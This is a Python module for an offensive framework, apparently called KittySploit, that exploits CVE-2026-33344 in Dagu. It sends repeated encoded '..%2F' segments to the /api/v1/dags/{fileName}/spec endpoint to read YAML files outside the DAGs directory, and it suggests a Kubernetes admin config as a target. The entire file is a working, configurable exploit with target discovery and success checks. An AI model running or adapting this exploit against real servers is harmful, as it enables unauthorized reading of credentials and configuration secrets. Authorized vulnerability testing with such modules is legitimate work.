#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""CVE-2026-33344 — Dagu locateDAG traversal via %2F in {fileName}."""

from __future__ import annotations

import json

from kittysploit import *
from lib.protocols.http.http_client import Http_client


class Module(Auxiliary, Http_client):
    __info__ = {
        "name": "Dagu CVE-2026-33344 YAML traversal read",
        "description": (
            "Reads a .yaml/.yml file outside the DAGs directory using "
            "encoded slashes in /api/v1/dags/{fileName}/spec."
        ),
        "author": ["KittySploit Team"],
        "cve": ["CVE-2026-33344"],
        "references": [
            "https://nvd.nist.gov/vuln/detail/CVE-2026-33344",
            "https://github.com/dagu-org/dagu/security/advisories/GHSA-ph8x-4jfv-v9v8",
        ],
        "tags": ["dagu", "lfi", "cve-2026-33344", "auxiliary"],
        "agent": {
            "approval_required": True,
            "produces": ["file_read", "sensitive_data"],
            "chain": {
                "suggested_followups": ["scanner/http/dagu_cve_2026_33344_detect"],
            },
        },
    }

    yaml_path = OptString(
        "",
        "Target .yaml/.yml path on server (e.g. etc/kubernetes/admin.conf). "
        "Empty = try a discovered DAG name via list API.",
        required=False,
    )
    traversal_depth = OptInt(6, "Number of ..%2F segments", required=False)
    api_key = OptString("", "Dagu API bearer token if auth enabled", required=False)

    def _headers(self):
        key = str(self.api_key or "").strip()
        if key:
            return {"Authorization": f"Bearer {key}"}
        return {}

    def _read_spec(self, file_segment: str):
        return self.http_request(
            "GET",
            f"/api/v1/dags/{file_segment}/spec",
            headers=self._headers(),
            allow_redirects=False,
        )

    def _discover_dag_name(self):
        r = self.http_request(
            "GET",
            "/api/v1/dags",
            headers=self._headers(),
            allow_redirects=False,
        )
        if not r or int(r.status_code or 0) not in (200, 401):
            return ""
        try:
            data = json.loads(r.text or "[]")
        except json.JSONDecodeError:
            return ""
        if isinstance(data, list) and data:
            item = data[0]
            if isinstance(item, dict):
                return str(item.get("name") or item.get("fileName") or "")
            return str(item)
        if isinstance(data, dict):
            items = data.get("dags") or data.get("items") or []
            if items and isinstance(items[0], dict):
                return str(items[0].get("name") or items[0].get("fileName") or "")
        return ""

    def run(self):
        target = str(self.yaml_path or "").strip().lstrip("/")
        if not target:
            name = self._discover_dag_name()
            if name:
                target = f"{name}.yaml"
            else:
                print_error("Set yaml_path or expose /api/v1/dags list")
                return False
        if not (target.endswith(".yaml") or target.endswith(".yml")):
            print_error("Target must end with .yaml or .yml")
            return False
        enc = target.replace("/", "%2F")
        depth = max(3, min(int(self.traversal_depth or 6), 12))
        prefix = "..%2F" * depth
        segment = f"{prefix}{enc}"
        r = self._read_spec(segment)
        if not r or int(r.status_code or 0) != 200:
            print_error("Traversal read failed (auth or path?)")
            return False
        body = r.text or ""
        if "not_found" in body or "DAG not found" in body:
            print_error("File not found or traversal blocked")
            return False
        markers = ("steps", "schedule", "name", "spec", "tasks", "pipeline")
        blob = body.lower()
        if not any(m in blob for m in markers):
            print_error("Response does not look like DAG/YAML spec JSON")
            return False
        print_success(f"Read YAML via /api/v1/dags/{segment[:48]}.../spec")
        print_status(body[:800])
        self.set_info(
            severity="high",
            cve="CVE-2026-33344",
            yaml_path=target,
            traversal_depth=depth,
        )
        return True